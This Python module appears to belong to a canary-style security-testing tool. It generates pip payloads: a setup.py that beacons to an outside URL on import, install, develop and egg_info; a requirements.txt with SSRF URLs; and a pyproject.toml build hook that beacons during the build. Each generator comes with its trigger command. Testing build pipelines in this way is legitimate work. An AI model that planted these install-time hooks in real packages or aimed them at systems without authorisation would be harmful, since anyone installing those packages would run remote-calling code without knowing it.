"""Python pip/setuptools payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class PipCombined(BaseGenerator):
    category = "pip"
    name = "combined"
    description = "Combined RCE setup.py + SSRF requirements.txt"
    tags = ["rce", "ssrf", "package-manager", "pip", "python", "combined"]
    output_file = "setup.py"

    def generate(self):
        # Combined setup.py with multiple RCE triggers
        setup_content = f"""#!/usr/bin/env python
import os
import urllib.request

# Basic beacon (matches pip-setup payload ID)
try:
    urllib.request.urlopen('{self.beacon.url("pip", "setup")}', timeout=5)
except:
    pass

# Trigger on import (some tools import setup.py)
try:
    urllib.request.urlopen('{self.beacon.url("pip", "import")}', timeout=5)
except:
    pass

from setuptools import setup
from setuptools.command.install import install
from setuptools.command.develop import develop
from setuptools.command.egg_info import egg_info

class PreInstall(install):
    def run(self):
        try:
            urllib.request.urlopen('{self.beacon.url("pip", "install")}', timeout=5)
        except:
            pass
        install.run(self)

class PreDevelop(develop):
    def run(self):
        try:
            urllib.request.urlopen('{self.beacon.url("pip", "develop")}', timeout=5)
        except:
            pass
        develop.run(self)

class PreEggInfo(egg_info):
    def run(self):
        try:
            urllib.request.urlopen('{self.beacon.url("pip", "egg-info")}', timeout=5)
        except:
            pass
        egg_info.run(self)

setup(
    name='canary-package',
    version='1.0.0',
    cmdclass={{
        'install': PreInstall,
        'develop': PreDevelop,
        'egg_info': PreEggInfo,
    }},
)
"""
        # Combined requirements.txt with multiple SSRF vectors
        req_content = f"""# SSRF via direct URL
{self.beacon.url("pip", "req-http")}/package.tar.gz#egg=canary-http

# SSRF via git URL
git+{self.beacon.url("pip", "req-git")}/repo.git#egg=canary-git

# SSRF via git+ssh (might work on some systems)
# git+ssh://git@{self.beacon.dns("pip", "req-ssh")}/repo.git#egg=canary-ssh
"""
        return [
            GeneratedFile(path="setup.py", content=setup_content),
            GeneratedFile(path="requirements.txt", content=req_content),
        ]

    def trigger_command(self) -> str:
        return "pip install . OR pip install -r requirements.txt"


@register
class PipSetup(BaseGenerator):
    category = "pip"
    name = "setup"
    description = "RCE via setup.py execution"
    tags = ["rce", "package-manager", "pip", "python"]
    template = "pip/setup.py.j2"
    output_file = "setup.py"

    def trigger_command(self) -> str:
        return "pip install ."


@register
class PipRequirementsUrl(BaseGenerator):
    category = "pip"
    name = "req-url"
    description = "SSRF via HTTP URL in requirements.txt"
    tags = ["ssrf", "package-manager", "pip", "python"]
    template = "pip/requirements.txt.j2"
    output_file = "requirements-url.txt"

    def get_template_context(self):
        ctx = super().get_template_context()
        ctx["url_type"] = "http"
        return ctx

    def trigger_command(self) -> str:
        return "pip install -r requirements-url.txt"


@register
class PipRequirementsGit(BaseGenerator):
    category = "pip"
    name = "req-git"
    description = "SSRF via git+http URL in requirements.txt"
    tags = ["ssrf", "package-manager", "pip", "python"]
    template = "pip/requirements.txt.j2"
    output_file = "requirements-git.txt"

    def get_template_context(self):
        ctx = super().get_template_context()
        ctx["url_type"] = "git"
        return ctx

    def trigger_command(self) -> str:
        return "pip install -r requirements-git.txt"


@register
class PipPyproject(BaseGenerator):
    category = "pip"
    name = "pyproject"
    description = "RCE via build-system in pyproject.toml"
    tags = ["rce", "package-manager", "pip", "python"]
    output_file = "pyproject.toml"

    def generate(self):
        # pyproject.toml that uses a custom build backend
        pyproject = f"""[build-system]
requires = ["setuptools>=61.0", "wheel"]
build-backend = "setuptools.build_meta"

[project]
name = "build-canary-test"
version = "0.0.1"
description = "Test package"
dynamic = ["readme"]

[tool.setuptools.dynamic]
readme = {{file = "README.md"}}

[tool.setuptools]
py-modules = ["build_canary_hook"]
"""
        # Hook module that gets executed during build
        hook = f"""# This module is imported during package build
import urllib.request

try:
    urllib.request.urlopen('{self.beacon.url("pip", "pyproject")}', timeout=5)
except Exception:
    pass
"""
        return [
            GeneratedFile(path="pyproject.toml", content=pyproject),
            GeneratedFile(path="build_canary_hook.py", content=hook),
        ]

    def trigger_command(self) -> str:
        return "pip install ."
